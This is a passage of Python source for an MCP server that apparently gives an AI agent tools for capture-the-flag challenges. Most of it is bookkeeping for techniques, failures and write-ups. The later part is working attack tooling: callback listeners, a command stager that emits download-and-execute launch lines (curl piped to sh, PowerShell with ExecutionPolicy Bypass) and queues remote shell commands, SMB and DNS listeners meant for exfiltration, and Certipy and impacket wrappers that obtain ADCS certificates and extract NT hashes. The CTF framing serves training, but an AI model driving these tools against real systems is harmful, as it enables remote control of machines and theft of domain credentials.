    challenge_id: str,
    technique_id: str = "",
    playbook_id: str = "",
    status: str = "unknown",
    success: bool = False,
    evidence: str = "",
    tools: list[str] | None = None,
    duration_ms: int = 0,
    run_id: str = "",
    flag_verified: bool = False,
    technique_name: str = "",
    category: str = "",
    subcategory: str = "",
) -> dict[str, Any]:
    """Record challenge-specific technique feedback for future ranking.

    This is separate from playbook validation: a successful challenge attempt
    does not make the technique independently verified, and a failed attempt
    does not invalidate it.  For a novel technique that has no playbook yet,
    pass ``technique_name`` (it is slugged into an ad-hoc technique id).
    """
    runtime = get_runtime()
    try:
        store = PlaybookStore(runtime.settings)
        playbook = store.get_playbook(playbook_id) if playbook_id else None
        if playbook:
            technique_id = technique_id or str(playbook.get("technique_id") or "")
        if not technique_id and technique_name.strip():
            technique_id = "adhoc-" + re.sub(
                r"[^a-z0-9]+", "-", technique_name.lower()
            ).strip("-")[:80]
        if not technique_id:
            return _error(
                "missing_technique",
                "technique_id, playbook_id, or technique_name is required",
            )
        result = store.record_attempt(
            challenge_id=challenge_id,
            run_id=run_id,
            technique_id=technique_id,
            playbook_id=playbook_id,
            category=category or str((playbook or {}).get("category") or ""),
            subcategory=subcategory or str((playbook or {}).get("subcategory") or ""),
            status=status,
            success=success,
            duration_ms=duration_ms,
            tools=tools or [],
            evidence=evidence,
            flag_verified=flag_verified,
        )
        if flag_verified:
            result["marked_verified"] = store.mark_attempts_verified(
                challenge_id, run_id=run_id, verified=True
            )
        return {"ok": True, **result}
    except Exception as exc:
        LOG.exception("record_attempt_feedback failed")
        return _error("attempt_feedback_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def record_failure(
    challenge_id: str,
    technique: str,
    evidence_ruled_out: str,
    why_relevant: str = "",
    challenge_name: str = "",
    category: str = "",
    description: str = "",
    tools: list[str] | None = None,
    next_approach: str = "",
    technique_id: str = "",
    playbook_id: str = "",
    conditions_hash: str = "",
) -> dict[str, Any]:
    """Record a challenge-scoped failed approach (a dead end).

    The record includes the challenge context, why the technique looked
    relevant, the evidence that ruled it out, the tools used, and the next
    approach tried. It is stored separately from playbooks and technique
    validation: one challenge's failure is never a universal rule.
    """
    runtime = get_runtime()
    try:
        challenge = runtime.db.get_challenge(challenge_id) or {}
        if not conditions_hash:
            conditions_hash = challenge_conditions_hash(
                challenge,
                runtime.db.list_attachments(challenge_id),
            )
        result = PlaybookStore(runtime.settings).record_failure(
            challenge_id=challenge_id,
            technique=technique,
            evidence_ruled_out=evidence_ruled_out,
            challenge_name=challenge_name or str(challenge.get("name") or ""),
            category=category or str(challenge.get("category") or ""),
            description=description or str(challenge.get("description") or ""),
            why_relevant=why_relevant,
            tools=tools or [],
            next_approach=next_approach,
            technique_id=technique_id,
            playbook_id=playbook_id,
            conditions_hash=conditions_hash,
        )
        return result
    except PlaybookError as exc:
        return _error("invalid_failure_record", str(exc))
    except Exception as exc:
        LOG.exception("record_failure failed")
        return _error("failure_record_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def list_failures(
    challenge_id: str = "",
    technique: str = "",
    query: str = "",
    status: str = "dead_end",
    limit: int = 50,
) -> dict[str, Any]:
    """List challenge-scoped failed approaches, newest first.

    Set ``status=""`` to include superseded and reopened records. Failures are
    never returned as playbooks or reusable techniques.
    """
    runtime = get_runtime()
    try:
        records = PlaybookStore(runtime.settings).list_failures(
            challenge_id,
            technique=technique,
            query=query,
            status=status,
            limit=limit,
        )
        return {"ok": True, "count": len(records), "failures": records}
    except Exception as exc:
        LOG.exception("list_failures failed")
        return _error("list_failures_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def update_failure_status(
    failure_id: str,
    status: str = "superseded",
) -> dict[str, Any]:
    """Mark a failure record ``dead_end``, ``superseded``, or ``reopened``.

    History is preserved. Only ``dead_end`` records are considered by
    ``check_dead_ends``.
    """
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).set_failure_status(
            failure_id, status
        )
    except PlaybookError as exc:
        return _error("invalid_failure_status", str(exc))
    except Exception as exc:
        LOG.exception("update_failure_status failed")
        return _error("failure_status_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def check_dead_ends(
    challenge_id: str = "",
    technique: str = "",
    technique_id: str = "",
    playbook_id: str = "",
    description: str = "",
    category: str = "",
    tools: list[str] | None = None,
    evidence: str = "",
    conditions_hash: str = "",
    include_other_challenges: bool = True,
    limit: int = 5,
) -> dict[str, Any]:
    """Check whether an approach already failed on this challenge.

    A same-challenge match can set ``dead_end=true``. Matches from other
    challenges are always ``advisory_only=true`` and never block the technique.
    This is a warning surface, not a global technique blacklist.
    """
    runtime = get_runtime()
    try:
        return PlaybookStore(runtime.settings).check_dead_ends(
            challenge_id,
            technique=technique,
            technique_id=technique_id,
            playbook_id=playbook_id,
            description=description,
            category=category,
            tools=tools or [],
            evidence=evidence,
            conditions_hash=conditions_hash,
            include_other_challenges=include_other_challenges,
            limit=limit,
        )
    except Exception as exc:
        LOG.exception("check_dead_ends failed")
        return _error("dead_end_check_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def technique_feedback_stats(
    technique_id: str = "",
    category: str = "",
    limit: int = 50,
) -> dict[str, Any]:
    """Aggregate challenge-specific success/failure evidence for techniques."""
    runtime = get_runtime()
    try:
        stats = PlaybookStore(runtime.settings).attempt_stats(
            technique_id, category=category, limit=limit
        )
        return {"ok": True, "count": len(stats), "stats": stats}
    except Exception as exc:
        LOG.exception("technique_feedback_stats failed")
        return _error("feedback_stats_failed", f"{type(exc).__name__}: {exc}")


@mcp.tool()
def search_ctf_knowledge(
    query: str = "",
    category: str = "",
    limit: int = 20,
    include_graph: bool = True,
) -> dict[str, Any]:
    """Search reusable technique outcomes and optionally the Neo4j knowledge graph.

    Empty query with a category is useful before starting a solve: it returns
    techniques that previously succeeded in that category.
    """
    runtime = get_runtime()
    try:
        if not query and category:
            stats = runtime.db.technique_stats(category=category, limit=min(limit, 100))
            return {"ok": True, "mode": "technique_stats", "results": stats}
        return {"ok": True, **knowledge_search(
            runtime.db, runtime.settings, query,
            category=category, limit=min(limit, 100), include_graph=include_graph,
        )}
    except Exception as exc:
        LOG.exception("search_ctf_knowledge failed")
        return _error("search_failed", str(exc))


@mcp.tool()
def get_challenge_history(challenge_id: str) -> dict[str, Any]:
    """Show the complete investigation history for a challenge.

    Includes every run, technique step, finding, candidate, verification, and
    the latest write-up path.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        runs = runtime.db.list_runs(challenge_id, limit=20)
        history = []
        for item in runs:
            steps = runtime.db.list_steps(item["id"])
            history.append({
                **_compact_run(item),
                "steps": [
                    {
                        "technique_id": step["technique_id"],
                        "status": step["status"],
                        "attempt": step["attempt"],
                        "duration_ms": step["duration_ms"],
                        "summary": (step.get("summary") or step.get("error") or "")[:500],
                    }
                    for step in steps
                ],
            })
        return {
            "ok": True,
            "challenge": challenge,
            "runs": history,
            "findings": runtime.db.list_findings(challenge_id, limit=200),
            "candidates": candidate_list(runtime.db, challenge_id),
            "verifications": runtime.db.list_verifications(challenge_id, limit=50),
        }
    except Exception as exc:
        LOG.exception("get_challenge_history failed")
        return _error("history_failed", str(exc))


@mcp.tool()
def sync_challenge_to_neo4j(challenge_id: str) -> dict[str, Any]:
    """Upsert the challenge, techniques, findings, and hashed candidates into Neo4j."""
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        run = runtime.db.list_runs(challenge_id, limit=1)
        result = sync_challenge(runtime.settings, runtime.db, challenge, run[0] if run else None)
        return {"ok": result.get("ok", False), "challenge_id": challenge_id, **result}
    except Exception as exc:
        LOG.exception("sync_challenge_to_neo4j failed")
        return _error("neo4j_sync_failed", str(exc))


# ================================================================ reports/research
@mcp.tool()
def generate_writeup(challenge_id: str, include_markdown: bool = False) -> dict[str, Any]:
    """Generate a complete Markdown write-up from persisted evidence.

    The report distinguishes VERIFIED, STRONG CANDIDATE, and UNVERIFIED
    candidates. It is written to `reports/` and can optionally be returned.
    """
    runtime = get_runtime()
    try:
        challenge = _challenge(runtime.db, challenge_id)
        report = write_report(runtime.db, runtime.settings, challenge)
        return {
            "ok": True,
            "challenge_id": challenge_id,
            "path": report["path"],
            "bytes": report["bytes"],
            "markdown": report["markdown"] if include_markdown else report["markdown"][:6000],
            "truncated": not include_markdown and len(report["markdown"]) > 6000,
        }
    except Exception as exc:
        LOG.exception("generate_writeup failed")
        return _error("writeup_failed", str(exc))


@mcp.tool()
def search_github_resources(query: str, limit: int = 10, challenge_id: str = "") -> dict[str, Any]:
    """Search public GitHub repositories for CTF write-ups, tools, or challenge names.

    Read-only research. Results are leads, not verified solutions. If
    `CTF_HUNTER_GITHUB_TOKEN` is set it is used for rate limits.
    """
    runtime = get_runtime()
    try:
        text = (query or "").strip()
        if not 2 <= len(text) <= 200:
            return _error("invalid_query", "query must be 2-200 characters.")
        if not 1 <= limit <= 30:
            return _error("invalid_limit", "limit must be 1-30.")
        if challenge_id:
            _challenge(runtime.db, challenge_id)
        url = "https://api.github.com/search/repositories?" + urllib.parse.urlencode(
            {"q": text, "per_page": limit, "sort": "stars"}
        )
        headers = {"Accept": "application/vnd.github+json", "User-Agent": "ctf-hunter-mcp/0.1"}
        if runtime.settings.github_token:
            headers["Authorization"] = f"Bearer {runtime.settings.github_token}"
        request = urllib.request.Request(url, headers=headers)
        try:
            with urllib.request.urlopen(request, timeout=20) as response:
                payload = json.loads(response.read(4 * 1024 * 1024))
        except urllib.error.HTTPError as exc:
            return _error("github_http_error", f"GitHub returned HTTP {exc.code}.", exc.read(500).decode("utf-8", "replace"))
        except urllib.error.URLError as exc:
            return _error("github_unreachable", str(exc))
        repos = [
            {
                "full_name": item.get("full_name"), "url": item.get("html_url"),
                "description": (item.get("description") or "")[:500],
                "stars": item.get("stargazers_count", 0), "updated": item.get("updated_at", ""),
            }
            for item in payload.get("items", [])[:limit]
        ]
        if challenge_id:
            runtime.db.add_finding(
                challenge_id, kind="github_research", value=text, source=url,
                confidence=0.3, metadata={"repos": repos[:5]},
            )
        return {"ok": True, "query": text, "repositories": repos,
                "safety": "Research leads only. Do not execute downloaded code."}
    except Exception as exc:
        LOG.exception("search_github_resources failed")
        return _error("github_search_failed", str(exc))


@mcp.tool()
def decode_blob(data: str, max_depth: int = 2, challenge_id: str = "") -> dict[str, Any]:
    """Recursively decode base64/hex/base32/URL/ROT13/binary content and find flags."""
    if not data or len(data) > 2_000_000:
        return _error("invalid_data", "data must be 1-2000000 characters.")
    if not 1 <= max_depth <= 5:
        return _error("invalid_depth", "max_depth must be 1-5.")
    outputs = decode_text(data, depth=max_depth)
    flags = []
    if challenge_id:
        runtime = get_runtime()
        try:
            challenge = _challenge(runtime.db, challenge_id)
            for item in outputs:
                flags.extend(scan_text(
                    item["value"],
                    flag_regex=challenge.get("flag_regex", ""),
                    source=f"decode:{item['chain']}",
                    extra_patterns=runtime.settings.flag_patterns_list,
                ))
            _record_candidates(runtime.db, runtime.settings, challenge, flags)
        except Exception as exc:
            return _error("decode_failed", str(exc))
    else:
        for item in outputs:
            flags.extend(find_flags(item["value"], source=f"decode:{item['chain']}"))
    return {"ok": True, "decoded": outputs[:50], "flags": flags[:50]}


@mcp.tool()
def pwn_cyclic(length: int = 128, subpattern: str = "") -> dict[str, Any]:
    """Generate a de Bruijn cyclic pattern and optionally find a subpattern offset."""
    if not 8 <= length <= 10_000:
        return _error("invalid_length", "length must be 8-10000.")
    pattern = cyclic_pattern(length)
    offset = pattern.find(subpattern) if subpattern else -1
    return {"ok": True, "pattern": pattern, "length": len(pattern), "offset": offset}


# ---------------------------------------------------------------------------
# Managed callback listeners, stagers, ADCS wrappers and evidence logging
# ---------------------------------------------------------------------------
def _listener_storage(challenge_id: str, port: int, kind: str) -> Path:
    runtime = get_runtime()
    if challenge_id:
        challenge = _challenge(runtime.db, challenge_id)
        base = Path(challenge["workspace"]) / "callbacks" / f"{kind}-{port}"
    else:
        base = runtime.settings.data_dir / "callbacks" / f"{kind}-{port}"
    base.mkdir(parents=True, exist_ok=True)
    return base


def _listener(port: int):
    for item in callback_listeners.http_listeners():
        if item.port == int(port):
            return item
    return None


@mcp.tool()
def listener_start(
    port: int = 8080,
    host: str = "0.0.0.0",
    challenge_id: str = "",
    tls: bool = False,
    root: str = "",
) -> dict[str, Any]:
    """Start (or reuse) a managed HTTP/HTTPS callback listener.

    Captures every GET/POST/PUT (method, path, headers, body, SHA-256, remote
    address) under the challenge workspace, extracts flag-shaped strings, and
    serves files from `root` plus Windows tools at `/tools/<name>`.
    """
    try:
        if not 1 <= int(port) <= 65535:
            return _error("invalid_port", "port must be 1-65535")
        storage = _listener_storage(challenge_id, int(port), "http")
        root_path = Path(root).expanduser().resolve() if root else storage / "www"
        root_path.mkdir(parents=True, exist_ok=True)
        existed = _listener(int(port)) is not None
        try:
            item = callback_listeners.start_http(
                port=int(port), host=host, storage=storage, root=root_path, tls=tls,
                label=challenge_id or f"http-{port}",
            )
        except OSError as exc:
            return _error("listener_failed", str(exc), "Choose another port or stop the existing process.")
        status = item.status()
        status.update({
            "ok": True,
            "already_running": existed,
            "tools_url": f"{'https' if tls else 'http'}://{host}:{port}/tools/",
            "note": "Replace 0.0.0.0 with the target-reachable attacker IP in URLs.",
        })
        return status
    except Exception as exc:
        LOG.exception("listener_start failed")
        return _error("listener_start_failed", str(exc))


@mcp.tool()
def listener_stop(port: int = 8080) -> dict[str, Any]:
    """Stop a managed HTTP/HTTPS callback listener."""
    try:
        stopped = callback_listeners.stop_http(int(port))
        return {"ok": True, "port": int(port), "stopped": stopped}
    except Exception as exc:
        return _error("listener_stop_failed", str(exc))


@mcp.tool()
def listener_status(port: int = 0) -> dict[str, Any]:
    """Show status for one callback listener or all active listeners."""
    try:
        if int(port) > 0:
            item = _listener(int(port))
            return {"ok": True, "listener": item.status() if item else None}
        return {
            "ok": True,
            "http": [item.status() for item in callback_listeners.http_listeners()],
            "smb": [item.status() for item in callback_listeners.smb_listeners()],
            "dns": [item.status() for item in callback_listeners.dns_listeners()],
        }
    except Exception as exc:
        return _error("listener_status_failed", str(exc))


@mcp.tool()
def listener_events(
    port: int = 8080,
    limit: int = 50,
    since_id: int = 0,
    challenge_id: str = "",
    capture_flags: bool = False,
) -> dict[str, Any]:
    """Return captured callback events, artifacts and extracted flag candidates.

    With `capture_flags=true` and a challenge_id, any flag-shaped string found
    in captured bodies is recorded and verified as a challenge candidate.
    """
    try:
        item = _listener(int(port))
        if not item:
            return _error("no_listener", f"no HTTP listener on port {port}")
        events = item.events(limit=min(max(limit, 1), 500), since_id=max(since_id, 0))
        artifacts = item.artifacts(limit=min(max(limit, 1), 500))
        captured = []
        if capture_flags and challenge_id:
            runtime = get_runtime()
            challenge = _challenge(runtime.db, challenge_id)
            seen = set()
            for event in events:
                for flag in event.get("flags", []):
                    value = str(flag.get("value", ""))
                    if value and value not in seen:
                        seen.add(value)
                        captured.append({
                            "value": value,
                            "source": flag.get("source") or f"callback:{event.get('path')}",
                            "method": "callback_capture",
                        })
            captured = _record_candidates(runtime.db, runtime.settings, challenge, captured)
        return {
            "ok": True,
            "port": int(port),
            "count": len(events),
            "events": events,
            "artifacts": artifacts,
            "captured_flags": captured,
        }
    except Exception as exc:
        LOG.exception("listener_events failed")
        return _error("listener_events_failed", str(exc))


@mcp.tool()
def stager_create(
    port: int = 8080,
    session_id: str = "",
    shell: str = "cmd",
    interval: int = 3,
    public_host: str = "",
) -> dict[str, Any]:
    """Create a polling command-stager session for a running listener.

    Returns the session id, a ready-to-run launch command, and the script.
    `shell` is one of cmd, powershell, bash. The target must reach `public_host`.
    """
    try:
        item = _listener(int(port))
        if not item:
            return _error("no_listener", f"no HTTP listener on port {port}")
        shell = (shell or "cmd").lower()
        if shell not in {"cmd", "powershell", "bash"}:
            return _error("invalid_shell", "shell must be cmd, powershell or bash")
        created = item.stager_create(session_id)
        sid = created["session_id"]
        host = public_host or item.host
        base = f"{'https' if item.tls else 'http'}://{host}:{item.port}"
        script_url = f"{base}/stager/{sid}/script.{shell}"
        if shell == "cmd":
            launch = f'curl -fsS {script_url} -o %TEMP%\\ctf-stager.bat & %TEMP%\\ctf-stager.bat'
        elif shell == "powershell":
            launch = (f'powershell -NoProfile -ExecutionPolicy Bypass -c "iwr {script_url} '
                      f'-UseBasicParsing -OutFile $env:TEMP\\ctf-stager.ps1; & $env:TEMP\\ctf-stager.ps1"')
        else:
            launch = f"curl -fsS {script_url} | sh"
        return {
            "ok": True,
            "session_id": sid,
            "shell": shell,
            "script_url": script_url,
            "launch": launch,
            "script": callback_listeners.stager_script(shell, base, sid, max(1, min(interval, 60))),
            "next": "stager_queue -> execute a command -> stager_output",
        }
    except Exception as exc:
        LOG.exception("stager_create failed")
        return _error("stager_create_failed", str(exc))


@mcp.tool()
def stager_queue(port: int = 8080, session_id: str = "", command: str = "") -> dict[str, Any]:
    """Queue a shell command for a stager session."""
    try:
        item = _listener(int(port))
        if not item:
            return _error("no_listener", f"no HTTP listener on port {port}")
        if not session_id or not command.strip():
            return _error("invalid_request", "session_id and command are required")
        queued = item.stager_queue(session_id, command)
        return {"ok": True, "port": int(port), "session_id": session_id, "queued": queued}
    except Exception as exc:
        return _error("stager_queue_failed", str(exc))


@mcp.tool()
def stager_output(port: int = 8080, session_id: str = "", limit: int = 20) -> dict[str, Any]:
    """Return output uploaded by a stager session."""
    try:
        item = _listener(int(port))
        if not item:
            return _error("no_listener", f"no HTTP listener on port {port}")
        outputs = item.stager_outputs(session_id, limit=min(max(limit, 1), 100))
        return {"ok": True, "port": int(port), "session_id": session_id, "count": len(outputs), "outputs": outputs}
    except Exception as exc:
        return _error("stager_output_failed", str(exc))


@mcp.tool()
def stager_status(port: int = 8080, session_id: str = "") -> dict[str, Any]:
    """Return queued/sent commands and recent output for a stager session."""
    try:
        item = _listener(int(port))
        if not item:
            return _error("no_listener", f"no HTTP listener on port {port}")
        return {"ok": True, "port": int(port), "status": item.stager_status(session_id)}
    except Exception as exc:
        return _error("stager_status_failed", str(exc))


@mcp.tool()
def smb_start(
    port: int = 445,
    challenge_id: str = "",
    share: str = "share",
    username: str = "",
    password: str = "",
    serve_tools: bool = True,
) -> dict[str, Any]:
    """Start an SMB share (impacket-smbserver) for file transfer and exfiltration."""
    try:
        storage = _listener_storage(challenge_id, int(port), "smb")
        try:
            item = callback_listeners.start_smb(
                port=int(port), storage=storage, share=share,
                username=username, password=password,
            )
        except Exception as exc:
            return _error("smb_failed", str(exc), "Port 445 may be in use; stop Samba or use another port.")
        if serve_tools:
            for name in ("Rubeus.exe", "Certify.exe"):
                source = callback_listeners.WINDOWS_TOOLS / name
                if source.is_file():
                    shutil.copy2(source, item.root / name)
        status = item.status()
        status.update({"ok": True, "unc": f"\\\\ATTACKER_IP\\{share}"})
        return status
    except Exception as exc:
        LOG.exception("smb_start failed")
        return _error("smb_start_failed", str(exc))


@mcp.tool()
def smb_stop(port: int = 445) -> dict[str, Any]:
    """Stop an SMB listener."""
    try:
        return {"ok": True, "port": int(port), "stopped": callback_listeners.stop_smb(int(port))}
    except Exception as exc:
        return _error("smb_stop_failed", str(exc))


@mcp.tool()
def smb_status(port: int = 445) -> dict[str, Any]:
    """Show an SMB listener and the files received in its share."""
    try:
        for item in callback_listeners.smb_listeners():
            if item.port == int(port):
                return {"ok": True, "listener": item.status()}
        return {"ok": True, "listener": None}
    except Exception as exc:
        return _error("smb_status_failed", str(exc))


@mcp.tool()
def dns_start(port: int = 53, host: str = "0.0.0.0", challenge_id: str = "") -> dict[str, Any]:
    """Start a UDP DNS query logger for out-of-band exfiltration."""
    try:
        storage = _listener_storage(challenge_id, int(port), "dns")
        try:
            item = callback_listeners.start_dns(port=int(port), host=host, storage=storage)
        except PermissionError:
            return _error("dns_permission", "binding UDP 53 requires root", "Use a high port or run as root.")
        except OSError as exc:
            return _error("dns_failed", str(exc), "Port 53 may be in use (systemd-resolved).")
        status = item.status()
        status.update({"ok": True, "note": "Point the target resolver at ATTACKER_IP; queries are logged as qname."})
        return status
    except Exception as exc:
        return _error("dns_start_failed", str(exc))


@mcp.tool()
def dns_stop(port: int = 53) -> dict[str, Any]:
    """Stop a DNS listener."""
    try:
        return {"ok": True, "port": int(port), "stopped": callback_listeners.stop_dns(int(port))}
    except Exception as exc:
        return _error("dns_stop_failed", str(exc))


@mcp.tool()
def dns_events(port: int = 53, limit: int = 100) -> dict[str, Any]:
    """Return captured DNS queries (potential exfil data)."""
    try:
        for item in callback_listeners.dns_listeners():
            if item.port == int(port):
                events = item.events(limit=min(max(limit, 1), 1000))
                return {"ok": True, "port": int(port), "count": len(events), "events": events}
        return _error("no_listener", f"no DNS listener on port {port}")
    except Exception as exc:
        return _error("dns_events_failed", str(exc))


@mcp.tool()
def toolchain_status() -> dict[str, Any]:
    """Report availability and versions of the exploit toolchain."""
    tools = [
        ("ysoserial.net", "/opt/ctf-toolkit/windows-tools/ysoserial_pkg/Release/ysoserial.exe"),
        ("mono", shutil.which("mono") or ""),
        ("Rubeus.exe", "/opt/ctf-toolkit/windows-tools/Rubeus.exe"),
        ("Certify.exe", "/opt/ctf-toolkit/windows-tools/Certify.exe"),
        ("viewstate", shutil.which("viewstate") or "/opt/ctf-toolkit/bin/viewstate"),
        ("gadget_gen.rb", "/opt/ctf-toolkit/lib/gadget_gen.rb"),
        ("certipy", shutil.which("certipy") or ""),
        ("ticketConverter", shutil.which("impacket-ticketConverter") or ""),
        ("wmiexec", shutil.which("impacket-wmiexec") or ""),
        ("psexec", shutil.which("impacket-psexec") or ""),
        ("msfconsole", shutil.which("msfconsole") or ""),
        ("metasploit-ruby", "/opt/metasploit-framework/embedded/bin/ruby"),
    ]
    result = []
    for name, path in tools:
        exists = bool(path) and Path(path).exists()
        result.append({"name": name, "path": path, "ok": exists})
    return {"ok": True, "tools": result, "windows_tools_dir": str(callback_listeners.WINDOWS_TOOLS)}


@mcp.tool()
def adcs_request(
    username: str,
    ccache: str,
    target: str,
    dc_ip: str,
    ca: str,
    template: str,
    upn: str = "",
    dc_host: str = "",
    out: str = "administrator.pfx",
    timeout: int = 180,
) -> dict[str, Any]:
    """Request an ADCS certificate with Certipy using a Kerberos ccache (no password)."""
    try:
        if not Path(ccache).expanduser().is_file():
            return _error("missing_ccache", f"ccache not found: {ccache}")
        cmd = [
            "certipy", "req", "-u", username, "-k", "-no-pass",
            "-target", target, "-dc-ip", dc_ip,
            "-ca", ca, "-template", template, "-out", out,
        ]
        if dc_host:
            cmd += ["-dc-host", dc_host]
        if upn:
            cmd += ["-upn", upn]
        env = dict(os.environ, KRB5CCNAME=str(Path(ccache).expanduser().resolve()))
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=max(10, min(timeout, 900)), env=env)
        pfx = Path(out if out.lower().endswith(".pfx") else out + ".pfx")
        return {
            "ok": proc.returncode == 0,
            "returncode": proc.returncode,
            "command": " ".join(cmd),
            "stdout": proc.stdout[-20000:],
            "stderr": proc.stderr[-20000:],
            "pfx": str(pfx.resolve()) if pfx.is_file() else "",
        }
    except Exception as exc:
        return _error("adcs_request_failed", str(exc))


@mcp.tool()
def adcs_auth(pfx: str, dc_ip: str, domain: str = "", timeout: int = 180) -> dict[str, Any]:
    """Authenticate with an ADCS PFX via PKINIT and return the account NT hash."""
    try:
        path = Path(pfx).expanduser()
        if not path.is_file():
            return _error("missing_pfx", f"pfx not found: {pfx}")
        cmd = ["certipy", "auth", "-pfx", str(path.resolve()), "-dc-ip", dc_ip]
        if domain:
            cmd += ["-domain", domain]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=max(10, min(timeout, 900)))
        match = re.search(r"Got hash for '([^']+)':\s*([0-9a-fA-F:]{32,80})", proc.stdout)
        return {
            "ok": proc.returncode == 0,
            "returncode": proc.returncode,
            "stdout": proc.stdout[-20000:],
            "stderr": proc.stderr[-20000:],
            "principal": match.group(1) if match else "",
            "nt_hash": match.group(2).split(":")[-1] if match else "",
        }
    except Exception as exc:
        return _error("adcs_auth_failed", str(exc))


@mcp.tool()
def kerberos_to_ccache(kirbi: str, out: str = "") -> dict[str, Any]:
    """Convert a base64/kirbi Kerberos ticket to MIT ccache with impacket."""
    try:
        source = Path(kirbi).expanduser()
        if not source.is_file():
            return _error("missing_kirbi", f"kirbi not found: {kirbi}")
        destination = Path(out).expanduser() if out else source.with_suffix(".ccache")
        exe = shutil.which("impacket-ticketConverter") or shutil.which("ticketConverter.py")
        if not exe:
            return _error("missing_tool", "impacket-ticketConverter not found")
        proc = subprocess.run([exe, str(source), str(destination)], capture_output=True, text=True, timeout=60)
        return {
            "ok": proc.returncode == 0 and destination.is_file(),
            "returncode": proc.returncode,
            "ccache": str(destination.resolve()),
            "stdout": proc.stdout[-4000:],
            "stderr": proc.stderr[-4000:],
        }
    except Exception as exc:
        return _error("ticket_conversion_failed", str(exc))


@mcp.tool()
def evidence_log(
    challenge_id: str,
    command: str,
    output: str = "",
    exit_code: int = 0,
    metadata: dict | None = None,
) -> dict[str, Any]:
    """Persist a shell command and its output as challenge evidence.

    Writes a JSON record with stdout SHA-256, an output preview and a pointer
    to the raw artifact under the challenge workspace.
    """
    try:
        runtime = get_runtime()
        challenge = _challenge(runtime.db, challenge_id)
        folder = Path(challenge["workspace"]) / "evidence"
        folder.mkdir(parents=True, exist_ok=True)
        encoded = output.encode("utf-8", "replace")
        digest = hashlib.sha256(encoded).hexdigest()
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S-%f")
        path = folder / f"cmd-{stamp}.json"
        record = {
            "time": datetime.now().isoformat(),
            "command": command,
            "exit_code": int(exit_code),
            "stdout_sha256": digest,
            "stdout_bytes": len(encoded),
            "output": output[:1_000_000],
            "metadata": metadata or {},
            "workspace": challenge["workspace"],
        }
        path.write_text(json.dumps(record, ensure_ascii=False, indent=2), encoding="utf-8")
        finding_id = runtime.db.add_finding(
            challenge["id"], kind="command", value=command[:300],
            source=str(path), confidence=0.8,
            metadata={"exit_code": exit_code, "stdout_sha256": digest, "file": str(path), **(metadata or {})},
        )
        return {"ok": True, "path": str(path), "sha256": digest, "finding_id": finding_id}
    except Exception as exc:
        return _error("evidence_log_failed", str(exc))


@mcp.tool()
def adcs_find(
    username: str,
    dc_ip: str,
    password: str = "",
    hashes: str = "",
    ccache: str = "",
    dc_host: str = "",
    target: str = "",
    vulnerable: bool = True,
    timeout: int = 240,
) -> dict[str, Any]:
    """Enumerate ADCS with Certipy find and surface ESC misconfigurations.

    Supply exactly one credential source: password, hashes (LM:NT) or a
    Kerberos ccache (with -k -no-pass).
    """
    try:
        cmd = ["certipy", "find", "-u", username, "-dc-ip", dc_ip, "-stdout"]
        env = dict(os.environ)
        if ccache:
            if not Path(ccache).expanduser().is_file():
                return _error("missing_ccache", f"ccache not found: {ccache}")
            cmd += ["-k", "-no-pass"]
            env["KRB5CCNAME"] = str(Path(ccache).expanduser().resolve())
        elif hashes:
            cmd += ["-hashes", hashes]
        elif password:
            cmd += ["-p", password]
        else:
            return _error("missing_credentials", "provide password, hashes or ccache")
        if dc_host:
            cmd += ["-dc-host", dc_host]
        if target:
            cmd += ["-target", target]
        if vulnerable:
            cmd.append("-vulnerable")
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=max(10, min(timeout, 900)), env=env)
        interesting = [
            line.strip() for line in proc.stdout.splitlines()
            if any(marker in line for marker in ("ESC", "Certificate Templates", "Vulnerabilities", "Enabled"))
        ]
        return {
            "ok": proc.returncode == 0,
            "returncode": proc.returncode,
            "stdout": proc.stdout[-30000:],
            "stderr": proc.stderr[-10000:],
            "highlights": interesting[:80],
        }
    except Exception as exc:
        return _error("adcs_find_failed", str(exc))
